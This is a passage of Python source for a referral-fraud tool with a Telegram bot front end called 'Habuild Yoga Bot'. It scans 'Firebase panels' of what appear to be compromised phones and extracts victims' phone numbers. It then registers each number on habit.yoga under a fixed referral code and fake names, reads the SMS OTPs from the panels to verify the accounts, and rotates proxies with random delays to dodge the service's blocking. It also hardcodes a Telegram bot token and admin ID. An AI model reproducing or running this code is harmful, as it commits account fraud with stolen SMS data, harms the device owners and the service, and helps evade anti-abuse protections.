            "Referer": "https://habit.yoga/",
            "Sec-Ch-Ua": '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
            "Sec-Ch-Ua-Mobile": "?1",
            "Sec-Ch-Ua-Platform": '"Android"',
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "cross-site",
        }

    @staticmethod
    def _says_contact_support(body) -> bool:
        msg = str(body.get("message", "")) if isinstance(body, dict) else str(body)
        return "contact support" in msg.lower()

    def _post_retry(self, path, body):
        last_code = None
        last_body = None
        dead = 0
        throttled = 0
        blocked = 0
        last_err = ""
        while dead < 12 and throttled < 8 and blocked < 8:
            proxy = pick_proxy()
            proxy_url = proxy["http"] if proxy else None
            try:
                r = requests.post(
                    f"{self.auth_url}{path}",
                    json=body,
                    headers=self.base_headers,
                    proxies=proxy,
                    timeout=TIMEOUT,
                )
                last_code = r.status_code
                try:
                    last_body = r.json()
                except ValueError:
                    text = r.text[:300]
                    last_body = {"raw": text}
                    if r.status_code == 403 and "<html" in text.lower():
                        last_body = {"blocked": True, "raw": text[:120]}
                if r.status_code == 418:
                    throttled += 1
                    time.sleep(random.uniform(0.1, 0.3))
                    continue
                if r.status_code in (429, 403) and POOL.has_any():
                    throttled += 1
                    if r.status_code == 403:
                        POOL.mark_bad(proxy_url)
                    if throttled < 8:
                        time.sleep(random.uniform(0.2, 0.5))
                        continue
                    return r.status_code, last_body
                if (r.status_code == 400 and POOL.has_any()
                        and self._says_contact_support(last_body)):
                    blocked += 1
                    POOL.mark_bad(proxy_url)
                    if blocked < 8:
                        time.sleep(random.uniform(0.2, 0.5))
                        continue
                    return 400, last_body
                return r.status_code, last_body
            except Exception as e:
                dead += 1
                POOL.mark_bad(proxy_url)
                last_code = 0
                last_err = f"{type(e).__name__}: {str(e)[:70]}"
                last_body = {"error": str(e), "dead_attempts": dead, "throttle_attempts": throttled}
                continue
        last_body = last_body or {}
        if isinstance(last_body, dict):
            last_body["dead_attempts"] = dead
            last_body["throttle_attempts"] = throttled
            last_body["blocked_attempts"] = blocked
            if last_err:
                last_body["last_error"] = last_err
        return last_code, last_body

    def register_and_send_otp(self, phone):
        if not phone.startswith("+91"):
            phone = f"+91{phone}"
        names = ["Raj", "Priya", "Amit", "Neha", "Vikram", "Pooja", "Rahul", "Anjali"]
        name = f"{random.choice(names)}{random.choice(['Sharma', 'Verma', 'Gupta', 'Singh', 'Patel'])}"
        payload = {
            "name": name,
            "phoneNumber": phone,
            "referredBy": self.fixed_refer_code,
            "sourceData": {
                "type": "Referral",
                "refererurl": f"https://habit.yoga/{self.fixed_refer_code}",
                "timezone": "Asia/Kolkata",
            },
            "experimentMetaInfo": {
                "deviceId": str(uuid.uuid4()),
                "sessionId": str(uuid.uuid4()),
            },
        }
        code, data = self._post_retry("/public/user/v1/register-user", payload)
        if code == 0:
            da = (data or {}).get("dead_attempts", 0)
            ta = (data or {}).get("throttle_attempts", 0)
            err = (data or {}).get("last_error", "")
            return False, f"register: exhausted (dead={da}, 418={ta}) {err}".strip()
        if code == 403:
            return False, ("BLOCKED 403 — the server refuses this IP (AWS edge block). "
                           "Add working proxies to proxies.txt, or use an India VPN / mobile data.")
        if code == 429:
            return False, f"rate-limited 429 — {str(data)[:120]}"
        if code == 400 and self._says_contact_support(data):
            return False, "proxy flagged by server (400 'Please contact support') — add more proxies to proxies.txt"
        if code != 200:
            return False, f"register: HTTP {code} {str(data)[:120]}"
        time.sleep(random.uniform(1, 2))
        otp_payload = {
            "method": "phone_otp",
            "otpChannel": "sms",
            "phoneNumber": phone,
            "sourceData": {"type": "portal"},
            "registerUser": False,
            "experimentMetaInfo": {
                "deviceId": str(uuid.uuid4()),
                "sessionId": str(uuid.uuid4()),
            },
        }
        code, data = self._post_retry("/public/auth/v1/login", otp_payload)
        if code == 0:
            err = (data or {}).get("last_error", "")
            return False, f"otp-send: exhausted {err}".strip()
        if code == 403:
            return False, "BLOCKED 403 — the server refuses this IP (AWS edge block). Use proxies or an India VPN."
        if code == 429:
            return False, f"rate-limited 429 — {str(data)[:120]}"
        if code == 400 and self._says_contact_support(data):
            return False, "proxy flagged by server (400 'Please contact support') — add more proxies to proxies.txt"
        if code != 200:
            return False, f"otp-send: HTTP {code}"
        ref = (data or {}).get("data", {}).get("refrence_code")
        if not ref:
            return False, f"otp-send: no refrence_code ({str(data)[:120]})"
        return True, ref

    def verify_otp(self, phone, ref_code, otp):
        if not phone.startswith("+91"):
            phone = f"+91{phone}"
        payload = {
            "phone": phone,
            "reference_code": ref_code,
            "otp": otp,
            "experimentMetaInfo": {
                "deviceId": str(uuid.uuid4()),
                "sessionId": str(uuid.uuid4()),
            },
            "registerUser": False,
        }
        code, data = self._post_retry("/public/auth/v1/verify-otp", payload)
        if code == 0:
            err = (data or {}).get("last_error", "")
            return False, {"error": f"verify: exhausted {err}".strip()}
        if code == 403:
            return False, {"error": "BLOCKED 403 — the server refuses this IP (AWS edge block)"}
        if code == 400 and self._says_contact_support(data):
            return False, {"error": "proxy flagged by server (400 'Please contact support')"}
        if code == 200:
            return True, data
        return False, {"error": f"verify: HTTP {code} {str(data)[:120]}"}


async def process_referral_async(phone, firebase_url, client_id, ui=None):
    def say(text):
        if ui is not None:
            ui.above(text)
        else:
            log(text)

    if POOL.has_any() and pick_proxy() is None:
        return None

    await asyncio.sleep(random.uniform(0.3, 1.2))
    system = HabitYogaReferral()
    trigger_ms = int(time.time() * 1000)
    loop = asyncio.get_running_loop()

    success, ref_code = await loop.run_in_executor(None, system.register_and_send_otp, phone)
    if not success:
        with stats_lock:
            stats["failed"] += 1
        say(C.RED + f"  ✗ {phone} — {ref_code}" + C.RESET)
        return False

    otp = await poll_for_otp_async(firebase_url, client_id, trigger_ms)
    if not otp:
        with stats_lock:
            stats["failed"] += 1
        say(C.RED + f"  ✗ {phone} — OTP timeout in Firebase" + C.RESET)
        return False

    success, result = await loop.run_in_executor(None, system.verify_otp, phone, ref_code, otp)
    if success:
        with stats_lock:
            stats["success"] += 1
        say(C.GREEN + f"  ✓ {phone} — referral credited to {FIXED_REFER_CODE}" + C.RESET)
        return True
    with stats_lock:
        stats["failed"] += 1
    say(C.RED + f"  ✗ {phone} — verify failed: {result}" + C.RESET)
    return False


def _fmt_ago(ts) -> str:
    if not ts:
        return "never"
    secs = max(0.0, time.time() - ts)
    if secs < 60:
        return f"{int(secs)}s ago"
    if secs < 3600:
        return f"{int(secs // 60)}m ago"
    if secs < 86400:
        return f"{int(secs // 3600)}h ago"
    return f"{int(secs // 86400)}d ago"


def _health_bar(done: int, total: int, width: int = 16) -> str:
    frac = (done / total) if total else 0.0
    frac = max(0.0, min(frac, 1.0))
    filled = int(round(width * frac))
    return "#" * filled + "." * (width - filled)


def _host(url: str) -> str:
    host = re.sub(r"^https?://", "", url).split("/")[0].split(":")[0]
    return host.split(".")[0][:26] or host


def print_config(panels: int, raw_lines: int):
    print(f"Refer code   : {FIXED_REFER_CODE}")
    print(f"Panels       : {panels} links from {FIREBASE_FILE}"
          + (f" ({raw_lines - panels} junk lines skipped)" if raw_lines > panels else ""))
    print(f"Proxy pool   : {len(POOL.all)} IPs from {PROXY_FILE}")
    print(f"Workers      : {DEFAULT_WORKERS} referral / {FB_CONCURRENCY} panel scan / {FB_DEVICE_SEM} device reads")
    print(f"Skip rule    : panels with {FB_MAX_ONLINE}+ online (fake/spam) skipped")


def print_phase1_card(buckets: dict, elapsed: float, total_devices: int, total_online: int):
    live = buckets["live"]
    mega = buckets["mega"]
    idle = buckets["idle"]
    huge = buckets["huge"]
    empty = buckets["empty"]
    dead = buckets["dead"]
    total = len(live) + len(mega) + len(idle) + len(huge) + len(empty) + len(dead)
    pct = int(round(100 * (len(live) + len(mega)) / total)) if total else 0
    print()
    print("PHASE 1 - PANEL SCAN")
    print(f"  [{_health_bar(len(live) + len(mega), total)}] {pct}% live  {elapsed:.1f}s")
    print(f"  Panels checked         : {total}")
    print(f"  Live (<{FB_MAX_ONLINE} online)    : {len(live)}")
    if mega:
        print(f"  {FB_MAX_ONLINE}+ online (skip) : {len(mega)}")
    if idle:
        print(f"  Devices, 0 online      : {len(idle)}")
    if huge:
        print(f"  Huge (>10MB)           : {len(huge)}")
    print(f"  Empty                  : {len(empty)}")
    print(f"  Failed                 : {len(dead)}")
    for r in dead[:4]:
        print(f"    x {_host(r['url'])}  [{r.get('reason') or 'UNKNOWN'}]")
    print(f"  Accounted              : {len(live)}+{len(mega)}+{len(idle)}+{len(huge)}+{len(empty)}+{len(dead)} = {total}")
    print(f"  Total devices          : {total_devices:,}")
    print(f"  Online devices         : {total_online:,}")
    if live:
        print("  live panels:")
    for r in live:
        lat = r.get("latency")
        lat_s = f"{lat}ms" if lat is not None else "?"
        names = ", ".join(r.get("names", [])[:4]) or "-"
        if len(r.get("names", [])) > 4:
            names += f" +{len(r['names']) - 4}"
        print(f"  * {_host(r['url']):<26} {r['online']:>4}/{r['total']:<6} {lat_s:>6}  {names}")
    for r in mega:
        print(f"  - {_host(r['url']):<26} {r['online']:>4}/{r['total']:<6} skipped ({FB_MAX_ONLINE}+ online)")


def print_numbers_table(seen: dict, cap: int = 25):
    rows = sorted(seen.items(), key=lambda kv: kv[1][1] or kv[1][2] or 0, reverse=True)
    print()
    print("EXTRACTED NUMBERS")
    for i, (phone, meta) in enumerate(rows[:cap], 1):
        dev_id, otp_ts, msg_ts, panel, model, batt = meta
        otp_age = _fmt_ago(otp_ts) if otp_ts else ("sms " + _fmt_ago(msg_ts) if msg_ts else "no history")
        batt_s = f"{batt}%" if batt is not None else "?"
        model_s = (model[:14] or "unknown")
        print(f"  {i:>3}  +91{phone}  {model_s:<14} {batt_s:<6} {otp_age}")
        print(f"       {_host(panel)} · {dev_id[:18]}")
    if len(rows) > cap:
        print(f"       ... and {len(rows) - cap} more")


async def main_async():
    if not os.path.exists(FIREBASE_FILE):
        fail(f"{FIREBASE_FILE} not found — add your panel links (one per line).")
        return

    with open(FIREBASE_FILE, encoding="utf-8") as f:
        raw = [l.strip() for l in f if l.strip() and not l.strip().startswith("#")]

    panel_urls: List[str] = []
    for line in raw:
        url = parse_firebase_link(line.split("|")[0].strip())
        if url and url not in panel_urls:
            panel_urls.append(url)

    if not panel_urls:
        fail("No valid Firebase links found in l.txt.")
        return

    print_config(len(panel_urls), len(raw))
    hr()

    info(f"Phase 1 — scanning {len(panel_urls)} panels (full-table read, RAM-capped) ...")
    scan_bar = ProgressBar(len(panel_urls), "SCAN   ")
    counts = {"live": 0, "mega": 0}

    def _on_scan(done, total, res):
        if res.get("ok") and res.get("status") == "live":
            if res.get("online", 0) >= FB_MAX_ONLINE:
                counts["mega"] += 1
            else:
                counts["live"] += 1
        scan_bar.set(done, f"live {counts['live']} · skip {counts['mega']}")

    t0 = time.time()
    scan_bar.start("live 0 · skip 0")
    panel_results = await run_scan(panel_urls, on_done=_on_scan)
    elapsed1 = time.time() - t0
    scan_bar.finish(f"live {counts['live']} · skip {counts['mega']} · {elapsed1:.1f}s")

    buckets = {"live": [], "mega": [], "idle": [], "huge": [], "empty": [], "dead": []}
    for r in panel_results:
        if not r.get("ok"):
            buckets["dead"].append(r)
        elif r.get("status") == "huge":
            buckets["huge"].append(r)
        elif r.get("online", 0) >= FB_MAX_ONLINE:
            buckets["mega"].append(r)
        elif r.get("status") == "live":
            buckets["live"].append(r)
        elif r.get("status") == "idle":
            buckets["idle"].append(r)
        else:
            buckets["empty"].append(r)

    total_devices = sum(r.get("total", 0) for r in panel_results if r.get("ok"))
    total_online = sum(r.get("online", 0) for r in panel_results if r.get("ok"))
    with stats_lock:
        stats["scanned"] = len(panel_results)
        stats["online"] = total_online

    print_phase1_card(buckets, elapsed1, total_devices, total_online)

    if not buckets["live"]:
        if buckets["mega"]:
            warn(f"All live panels have {FB_MAX_ONLINE}+ online (fake/spam) — skipped. Nothing to extract.")
        else:
            fail("No live panel with online devices. Nothing to extract.")
        return

    hr()
    skipped_note = (f"  {C.DIM}({len(buckets['mega'])} × {FB_MAX_ONLINE}+ online panels skipped){C.RESET}"
                    if buckets["mega"] else "")
    info(f"Phase 2 — extracting numbers from {len(buckets['live'])} live panels{skipped_note}")
    extract_urls = [r["url"] for r in buckets["live"]]
    ext_bar = ProgressBar(len(extract_urls), "EXTRACT")
    found = {"n": 0}

    def _on_extract(done, total, rows, status):
        found["n"] += len(rows)
        ext_bar.set(done, f"{found['n']} numbers")

    t1 = time.time()
    ext_bar.start("0 numbers")
    extracted = await run_extract(extract_urls, on_done=_on_extract)
    elapsed2 = time.time() - t1
    ext_bar.finish(f"{found['n']} numbers · {elapsed2:.1f}s")

    if not extracted:
        fail("No phone numbers found in the live panels.")
        return

    seen = {}
    for phone, dev_id, otp_ts, msg_ts, panel, model, batt in extracted:
        if phone not in seen:
            seen[phone] = (dev_id, otp_ts, msg_ts, panel, model, batt)

    print_numbers_table(seen)
    jobs = [(p, meta[3], meta[0]) for p, meta in seen.items()]
    with stats_lock:
        stats["numbers"] = len(jobs)

    ok(f"Extracted {len(jobs)} unique numbers in {elapsed2:.1f}s")

    hr()
    info(f"Phase 3 — firing {len(jobs)} referrals with {DEFAULT_WORKERS} workers ...")
    print()

    ref_bar = ProgressBar(len(jobs), "REFER  ")
    ref_bar.start("✓ 0  ✗ 0")
    start = time.time()
    done_n = 0
    skipped_n = 0
    ref_lock = asyncio.Lock()
    sem = asyncio.Semaphore(DEFAULT_WORKERS)

    async def worker(phone, panel, dev_id):
        nonlocal done_n, skipped_n
        async with sem:
            try:
                res = await process_referral_async(phone, panel, dev_id, ui=ref_bar)
                if res is None:
                    async with ref_lock:
                        skipped_n += 1
            except Exception as e:
                log(f"  ✗ {phone} — worker crash: {e}")
                with stats_lock:
                    stats["failed"] += 1
            async with ref_lock:
                done_n += 1
                extra = f"✓ {stats['success']}  ✗ {stats['failed']}"
                if skipped_n:
                    extra += f"  skip {skipped_n}"
                ref_bar.set(done_n, extra)

    await asyncio.gather(*[worker(p, panel, dev_id) for p, panel, dev_id in jobs])
    elapsed3 = time.time() - start
    tail = f"✓ {stats['success']}  ✗ {stats['failed']}"
    if skipped_n:
        tail += f"  skip {skipped_n}"
    ref_bar.finish(f"{tail} · {elapsed3:.1f}s")
    if skipped_n:
        print()
        info(f"{skipped_n} numbers were skipped — all proxies are resting after being flagged. "
             "Run again in a few minutes, or add more proxies to proxies.txt.")

    if stats["success"] == 0 and jobs:
        print()
        if POOL.has_any():
            warn("All referrals failed. If you see 'contact support' or 'no free proxy', the server "
                 "flagged your proxy IPs — add more proxies to proxies.txt, or wait a few minutes.")
        else:
            warn("All referrals failed and no proxies are loaded. The API can block your IP "
                 "with 403 — add proxies to proxies.txt, or use an India VPN / mobile data.")

    print()
    print("FINAL REPORT")
    print(f"  Scan / Extract / Refer : {elapsed1:.1f}s / {elapsed2:.1f}s / {elapsed3:.1f}s")
    print(f"  Panels scanned         : {stats['scanned']} (live {len(buckets['live'])}, skipped {len(buckets['mega'])}, dead {len(buckets['dead'])})")
    print(f"  Online devices         : {stats['online']:,}")
    print(f"  Unique numbers         : {stats['numbers']}")
    succ = stats["success"]
    rate = (100 * succ / stats["numbers"]) if stats["numbers"] else 0
    print(f"  Referral success       : {succ} ({rate:.0f}%)")
    print(f"  Failed attempts        : {stats['failed']}")
    print(f"  Refer code             : {FIXED_REFER_CODE}")

# engine.* references stay valid inside this single file
engine = sys.modules[__name__]


# ============================================================
#  TELEGRAM BOT
# ============================================================

def load_dotenv(path: str = ".env") -> None:
    try:
        with open(path, encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                k, v = line.split("=", 1)
                k = k.strip()
                v = v.strip().strip('"').strip("'")
                if k and k not in os.environ:
                    os.environ[k] = v
    except OSError:
        pass


load_dotenv()

TOKEN = (os.environ.get("BOT_TOKEN") or "8856833413:AAF0Z-CTmA-H1s0MDrlfoXhx2WBg1ekRBpI").strip()
ADMIN_ID = int(str(os.environ.get("ADMIN_CHAT_ID") or "8470288692").strip())
API = f"https://api.telegram.org/bot{TOKEN}"

DATA_DIR = os.environ.get("DATA_DIR", "data")
STATE_FILE = os.path.join(DATA_DIR, "state.json")

SPEEDS = {
    "safe": {"workers": 2, "delay_min": 3.0, "delay_max": 6.0, "cooldown": 60},
    "normal": {"workers": 4, "delay_min": 1.5, "delay_max": 3.0, "cooldown": 40},
    "fast": {"workers": 8, "delay_min": 0.5, "delay_max": 1.5, "cooldown": 20},
}


def default_state():
    return {
        "ref_code": "",
        "speed": "safe",
        "workers": 2,
        "delay_min": 3.0,
        "delay_max": 6.0,
        "cooldown": 60,
        "proxy_window": 10,
        "proxies": [],
        "panels": [],
        "numbers": [],
        "otps": [],
        "last_scan": {"ts": 0, "live": [], "idle": [], "dead": [], "online": 0},
        "stats": {"scanned": 0, "online": 0, "extracted": 0, "success": 0, "failed": 0},
    }


def esc(s) -> str:
    return html.escape(str(s))


def kb(rows):
    return {"inline_keyboard": [[{"text": t, "callback_data": d} for (t, d) in row] for row in rows]}


MAIN_KB = kb([
    [("🔍 Scan Panels", "scan"), ("📱 Extract Numbers", "extract")],
    [("🚀 Start Referral", "refer"), ("⚡ Full Auto", "auto")],
    [("🔑 OTPs", "otps"), ("🔥 Firebase Panels", "panels")],
    [("🌐 Proxy Set", "proxy_set"), ("🗑 Remove Proxy", "proxy_rm")],
    [("🔄 Rotate Proxy", "proxy_rot"), ("📤 Export", "export")],
    [("⚙️ Settings", "settings"), ("📊 Status", "status")],
    [("⏹ Stop", "stop"), ("ℹ️ Help", "help")],
])

PANELS_KB = kb([
    [("➕ Add Panels (paste text or send .txt)", "panels_add")],
    [("📋 List Panels", "panels_list"), ("🗑 Clear Panels", "panels_clear")],
    [("🔙 Back", "menu")],
])

SETTINGS_KB = kb([
    [("🔑 Referral Code", "set_ref"), ("👷 Workers", "set_workers")],
    [("🐢 Speed Mode", "set_speed"), ("🪟 Proxy Window", "set_window")],
    [("⏱ Delay", "set_delay"), ("🔙 Back", "menu")],
])

HELP_TEXT = """ℹ️ <b>Habuild Yoga Bot</b>

Flow: <b>Scan panels → Extract numbers → Referral</b>

<b>Buttons</b>
🔍 <b>Scan</b> — check all Firebase panels for live devices
📱 <b>Extract</b> — pull phone numbers from the live panels
🚀 <b>Referral</b> — register + OTP + verify for every number
⚡ <b>Full Auto</b> — Scan → Extract → Referral in one go
🔑 <b>OTPs</b> — last OTPs received
🔥 <b>Firebase Panels</b> — add / list / clear panel links (paste text or send a .txt file)
🌐 <b>Proxy Set</b> — paste proxies (ip:port · ip:port:user:pass · user:pass@ip:port · http://...) or a rotate endpoint (http://user-rotate:pass@host:port/)
🗑 <b>Remove Proxy</b> — clear all proxies → direct mode
🔄 <b>Rotate Proxy</b> — switch to the next 10 proxies
📤 <b>Export</b> — numbers + OTPs as a .txt file
⚙️ <b>Settings</b> — referral code, workers, speed mode, delay, proxy window
📊 <b>Status</b> — everything at a glance
⏹ <b>Stop</b> — stop the running job

Proxy is optional — with an empty list everything runs direct.
Safety is built in: slow workers + random delays + a cooldown pause + proxy rotation whenever the server starts blocking."""

_PROXY_HOST_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]*$")


def looks_like_proxy(line: str) -> bool:
    line = (line or "").strip()
    if not line or " " in line:
        return False
    s = line.split("://", 1)[1] if "://" in line else line
    if "@" in s:
        s = s.split("@", 1)[1]
    s = s.split("/", 1)[0].strip()
    parts = s.split(":")
    if len(parts) == 2:
        host, port = parts
        return bool(_PROXY_HOST_RE.fullmatch(host)) and port.isdigit() and 2 <= len(port) <= 5
    if len(parts) == 4:
        if parts[1].isdigit():
            return bool(_PROXY_HOST_RE.fullmatch(parts[0]))
        if parts[3].isdigit():
            return bool(_PROXY_HOST_RE.fullmatch(parts[2]))
    return False


def parse_proxy_lines(text: str):
    out = []
    for raw in (text or "").splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        if " #" in line:
            line = line.split(" #", 1)[0].strip()
        if not looks_like_proxy(line):
            continue
        out.append(engine._normalize_proxy(line))
    return out


def parse_panel_lines(text: str):
    out = []
    for raw in (text or "").splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        url = engine.parse_firebase_link(line.split("|")[0].strip())
        if url and url not in out:
            out.append(url)
    return out


class TG:
    def __init__(self, token: str):
        self.token = token
        self.api = f"https://api.telegram.org/bot{token}"
        self.session = None

    async def open(self):
        self.session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=90))

    async def close(self):
        if self.session is not None:
            await self.session.close()

    async def call(self, method: str, **params):
        last = {"ok": False}
        for attempt in range(3):
            try:
                async with self.session.post(f"{self.api}/{method}", json=params) as r:
                    data = await r.json()
            except Exception:
                await asyncio.sleep(1 + attempt * 2)
                continue
            if data.get("ok"):
                return data
            if data.get("error_code") == 429:
                wait = int((data.get("parameters") or {}).get("retry_after", 3)) + 1
                await asyncio.sleep(min(wait, 30))
                last = data
                continue
            return data
        return last

    async def send(self, chat_id, text, reply_markup=None, parse_mode="HTML"):
        params = {"chat_id": chat_id, "text": text, "disable_web_page_preview": True}
        if parse_mode:
            params["parse_mode"] = parse_mode
        if reply_markup is not None:
            params["reply_markup"] = reply_markup
        return await self.call("sendMessage", **params)

    async def edit(self, chat_id, message_id, text, reply_markup=None, parse_mode="HTML"):
        params = {"chat_id": chat_id, "message_id": message_id, "text": text,
                  "disable_web_page_preview": True}
        if parse_mode:
            params["parse_mode"] = parse_mode
        if reply_markup is not None:
            params["reply_markup"] = reply_markup
        return await self.call("editMessageText", **params)

    async def send_doc(self, chat_id, filename: str, content: bytes, caption: str = ""):
        form = aiohttp.FormData()
        form.add_field("chat_id", str(chat_id))
        if caption:
            form.add_field("caption", caption)
        form.add_field("document", content, filename=filename, content_type="text/plain")
        try:
            async with self.session.post(f"{self.api}/sendDocument", data=form) as r:
                return await r.json()
        except Exception:
            return {"ok": False}


class Progress:
    def __init__(self, tg: TG, chat_id: int, text: str, reply_markup=None):
        self.tg = tg
        self.chat_id = chat_id
        self.text = text
        self.kb = reply_markup
        self.msg_id = None
        self.last_edit = 0.0
        self.last_text = ""

    async def start(self):
        res = await self.tg.send(self.chat_id, self.text, self.kb)
        if res.get("ok"):
            self.msg_id = res["result"]["message_id"]
            self.last_text = self.text
            self.last_edit = time.time()

    def set(self, text: str):
        self.text = text

    async def flush(self, force: bool = False):
        if self.msg_id is None:
            return
        now = time.time()
        if not force and now - self.last_edit < 2.5:
            return
        if self.text == self.last_text:
            return
        self.last_edit = now
        self.last_text = self.text
        await self.tg.edit(self.chat_id, self.msg_id, self.text, self.kb)


class Bot:
    def __init__(self):
        self.tg = TG(TOKEN)
        self.state = default_state()
        self.await_mode = None
        self.job_task = None
        self.job_name = ""
        self.save_lock = asyncio.Lock()

    def load(self):
        try:
            with open(STATE_FILE, encoding="utf-8") as f:
                data = json.load(f)
        except Exception:
            data = {}
        base = default_state()
        if isinstance(data, dict):
            for k, v in data.items():
                if k in base:
                    base[k] = v
        self.state = base
        for k, v in default_state().items():
            if k not in self.state:
                self.state[k] = v

    def save(self):
        try:
            os.makedirs(DATA_DIR, exist_ok=True)
            tmp = STATE_FILE + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(self.state, f, ensure_ascii=False)
            os.replace(tmp, STATE_FILE)
        except Exception:
            traceback.print_exc()

    def home_text(self) -> str:
        st = self.state
        nums = st["numbers"]
        ok = sum(1 for n in nums if n.get("status") == "ok")
        pinfo = engine.POOL.info()
        code = st.get("ref_code") or "not set"
        job = self.job_name if (self.job_task and not self.job_task.done()) else "idle"
        return (f"🤖 <b>Habuild Yoga Bot</b>\n\n"
                f"Panels: <b>{len(st['panels'])}</b> · Numbers: <b>{len(nums)}</b> (✓ {ok}) · "
                f"Proxies: <b>{pinfo['total']}</b> ({pinfo['active']} active)\n"
                f"Referral code: <code>{esc(code)}</code>\n"
                f"Speed: {st.get('speed', 'safe')} · Job: {esc(job)}\n\n"
                f"Pick an action 👇")

    def status_text(self) -> str:
        st = self.state
        nums = st["numbers"]
        ok = sum(1 for n in nums if n.get("status") == "ok")
        failed = sum(1 for n in nums if n.get("status") == "failed")
        pending = len(nums) - ok - failed
        pinfo = engine.POOL.info()
        ls = st.get("last_scan") or {}
        live = len(ls.get("live") or [])
        scan_age = time.strftime("%H:%M", time.localtime(ls.get("ts"))) if ls.get("ts") else "-"
        job = self.job_name if (self.job_task and not self.job_task.done()) else "idle"
        return (f"📊 <b>Status</b>\n\n"
                f"Referral code: <code>{esc(st.get('ref_code') or 'not set')}</code>\n"
                f"Panels: {len(st['panels'])} · live in last scan: {live} ({scan_age})\n"
                f"Numbers: {len(nums)} — ✓ {ok} · ✗ {failed} · pending {pending}\n"
                f"OTPs received: {len(st['otps'])}\n"
                f"Proxies: {pinfo['total']} total · {pinfo['active']} active (window {pinfo['window']}) · {pinfo['bad']} bad"
                f"{'' if pinfo['total'] else ' — direct mode'}\n"
                f"Mode: {st.get('speed', 'safe')} · workers {st.get('workers')} · "
                f"delay {st.get('delay_min')}–{st.get('delay_max')}s · cooldown {st.get('cooldown')}s\n"
                f"Job: {esc(job)}")

    # ---------------------------------------------------------------- jobs

    async def _refer_one(self, item):
        loop = asyncio.get_running_loop()
        system = engine.HabitYogaReferral()
        trigger_ms = int(time.time() * 1000)
        ok, ref = await loop.run_in_executor(None, system.register_and_send_otp, item["phone"])
        if not ok:
            return False, str(ref), None
        otp = await engine.poll_for_otp_async(item["panel"], item["dev"], trigger_ms)
        if not otp:
            return False, "OTP timeout in Firebase", None
        ok2, res = await loop.run_in_executor(None, system.verify_otp, item["phone"], ref, otp)
        if ok2:
            return True, "credited", otp
        return False, str(res)[:200], otp

    async def job_scan(self, progress: Progress) -> int:
        panels = list(self.state["panels"])
        if not panels:
            progress.set("⚠️ No panel links yet.\nOpen 🔥 Firebase Panels → ➕ Add Panels and paste your Firebase links.")
            return 0
        total = len(panels)
        counts = {"live": 0, "mega": 0}
        t0 = time.time()

        def on_done(done, tot, res):
            if res.get("ok") and res.get("status") == "live":
                if res.get("online", 0) >= engine.FB_MAX_ONLINE:
                    counts["mega"] += 1
                else:
                    counts["live"] += 1
            progress.set(f"🔍 Scanning panels… {done}/{tot}\n"
                         f"live {counts['live']} · skipped {counts['mega']} · {time.time() - t0:.0f}s")

        progress.set(f"🔍 Scanning {total} panels…")
        results = await engine.run_scan(panels, on_done=on_done)

        buckets = {"live": [], "mega": [], "idle": [], "huge": [], "empty": [], "dead": []}
        for r in results:
            if not r.get("ok"):
                buckets["dead"].append(r)
            elif r.get("status") == "huge":
                buckets["huge"].append(r)
            elif r.get("online", 0) >= engine.FB_MAX_ONLINE:
                buckets["mega"].append(r)
            elif r.get("status") == "live":
                buckets["live"].append(r)
            elif r.get("status") == "idle":
                buckets["idle"].append(r)
            else:
                buckets["empty"].append(r)

        online = sum(r.get("online", 0) for r in results if r.get("ok"))
        self.state["last_scan"] = {
            "ts": time.time(),
            "live": [r["url"] for r in buckets["live"]],
            "idle": [r["url"] for r in buckets["idle"]],
            "dead": [r["url"] for r in buckets["dead"]],
            "online": online,
        }
        self.state["stats"]["scanned"] = len(results)
        self.state["stats"]["online"] = online
        self.save()
        progress.set(f"✅ <b>Scan done</b> ({time.time() - t0:.0f}s)\n"
                     f"Live: {len(buckets['live'])} · Idle: {len(buckets['idle'])} · "
                     f"Skipped (500+ online): {len(buckets['mega'])} · Dead: {len(buckets['dead'])}\n"
                     f"Online devices: {online}")
        return len(buckets["live"])

    async def job_extract(self, progress: Progress) -> int:
        live = list((self.state.get("last_scan") or {}).get("live") or [])
        if not live:
            progress.set("⚠️ No live panels from the last scan.\nRun 🔍 Scan Panels first.")
            return 0
        total = len(live)
        found = {"n": 0}
        t0 = time.time()

        def on_done(done, tot, rows, status):
            found["n"] += len(rows)
            progress.set(f"📱 Extracting numbers… {done}/{tot} panels · {found['n']} numbers\n{time.time() - t0:.0f}s")

        progress.set(f"📱 Extracting from {total} live panels…")
        rows = await engine.run_extract(live, on_done=on_done)

        have = {n["phone"] for n in self.state["numbers"]}
        added = 0
        for row in rows:
            phone, dev_id, otp_ts, msg_ts, panel, model, batt = row
            if phone in have:
                continue
            have.add(phone)
            self.state["numbers"].append({
                "phone": phone, "dev": dev_id, "panel": panel,
                "model": model or "", "batt": batt, "status": "new",
            })
            added += 1
        self.state["stats"]["extracted"] = len(self.state["numbers"])
        self.save()
        progress.set(f"✅ <b>Extract done</b> ({time.time() - t0:.0f}s)\n"
                     f"New numbers: {added} · total {len(self.state['numbers'])}")
        return added

    async def job_refer(self, progress: Progress):
        code = (self.state.get("ref_code") or "").strip()
        if not code:
            progress.set("⚠️ Referral code not set.\nGo ⚙️ Settings → 🔑 Referral Code.")
            return
        engine.set_refer_code(code)
        todo = [n for n in self.state["numbers"] if n.get("status") != "ok"]
        if not todo:
            msg = ("✅ All numbers already credited." if self.state["numbers"]
                   else "⚠️ No numbers yet.\nRun 📱 Extract Numbers first.")
            progress.set(msg)
            return

        dmin = float(self.state.get("delay_min") or 3.0)
        dmax = max(dmin, float(self.state.get("delay_max") or 6.0))
        cooldown = int(self.state.get("cooldown") or 60)
        workers = max(1, int(self.state.get("workers") or 2))

        sem = asyncio.Semaphore(workers)
        gate = {"until": 0.0}
        c = {"done": 0, "ok": 0, "fail": 0, "streak": 0, "total": len(todo)}
        t0 = time.time()

        async def wait_gate():
            while True:
                left = gate["until"] - time.time()
                if left <= 0:
                    return
                await asyncio.sleep(min(left, 2.0))

        def render():
            mode = "proxies" if engine.POOL.has_any() else "direct"
            left = gate["until"] - time.time()
            extra = f"\n⏸ cooldown {int(left)}s (keeping it safe)" if left > 0 else ""
